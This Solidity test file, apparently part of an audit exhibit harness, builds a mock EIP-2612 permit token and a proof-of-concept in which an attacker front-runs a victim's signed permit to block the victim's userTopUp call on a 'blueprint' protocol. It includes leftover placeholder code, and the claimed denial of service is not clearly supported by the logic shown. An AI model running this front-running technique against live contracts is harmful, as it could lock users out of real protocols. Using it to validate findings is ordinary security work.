// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

// Minimal EIP-2612 permit token so the claim's precondition (permit-capable payment token)
// can be reached through real calls only.
contract MiniPermitToken_9111_L01_r4 {
    string public constant name = "Permit Token";
    mapping(address => uint256) public nonces;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => uint256) public balanceOf;
    bytes32 public constant PERMIT_TYPEHASH =
        keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");

    function DOMAIN_SEPARATOR() public view returns (bytes32) {
        return keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256(bytes(name)),
                keccak256(bytes("1")),
                block.chainid,
                address(this)
            )
        );
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "balance");
        require(allowance[from][msg.sender] >= amt, "allowance");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        return true;
    }

    function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)
        external
    {
        require(block.timestamp <= deadline, "expired");
        bytes32 structHash = keccak256(abi.encode(PERMIT_TYPEHASH, owner, spender, value, nonces[owner], deadline));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", DOMAIN_SEPARATOR(), structHash));
        address recovered = ecrecover(digest, v, r, s);
        require(recovered != address(0) && recovered == owner, "invalid sig");
        nonces[owner] += 1;
        allowance[owner][spender] = value;
    }
}

contract Exploit_9111_L01_r4 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    MiniPermitToken_9111_L01_r4 ptoken;

    function _setup() private {
        ptoken = new MiniPermitToken_9111_L01_r4();
        ptoken.mint(VICTIM, 1000e18);
        blueprint.addPaymentAddress(address(ptoken));
        blueprint.setCreateAgentTokenCost(address(ptoken), 100e18);
        _measureToken(address(ptoken));
    }

    function _signPermit(uint256 pk, address owner, address spender, uint256 value, uint256 deadline)
        private
        view
        returns (uint8 v, bytes32 r, bytes32 s)
    {
        bytes32 structHash = keccak256(abi.encode(MiniPermitToken_9111_L01_r4.permit.selector, owner)); // placeholder unused
        structHash;
        bytes32 sh = keccak256(
            abi.encode(
                keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)"),
                owner,
                spender,
                value,
                ptoken.nonces(owner),
                deadline
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", ptoken.DOMAIN_SEPARATOR(), sh));
        (v, r, s) = vm.sign(pk, digest);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        require(victim == VICTIM, "key mismatch");
        ptoken.mint(VICTIM, 0); // no-op keep

        uint256 deadline = block.timestamp + 1 hours;
        uint256 amount = 100e18;

        // Probe before: victim tops up successfully (using permit to set allowance, as claimed)
        (uint8 v, bytes32 r, bytes32 s) = _signPermit(pk, VICTIM, address(blueprint), amount, deadline);
        vm.prank(VICTIM);
        ptoken.permit(VICTIM, address(blueprint), amount, deadline, v, r, s);
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(ptoken), amount)
        );
        assertTrue(okBefore, "before probe failed");

        // Victim signs a fresh permit for the next top-up and broadcasts it.
        (uint8 v2, bytes32 r2, bytes32 s2) = _signPermit(pk, VICTIM, address(blueprint), amount, deadline);

        // Attacker front-runs: replays the victim's permit calldata with higher gas price.
        vm.prank(ATTACKER);
        ptoken.permit(VICTIM, address(blueprint), amount, deadline, v2, r2, s2);

        // Victim's own permit tx would now revert (nonce used); victim retries top-up anyway.
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(ptoken), amount)
        );

        // Claimed impact: fresh userTopUp must be permanently blocked.
        assertFalse(okAfter, "DoS not achieved: userTopUp still works");
    }
}

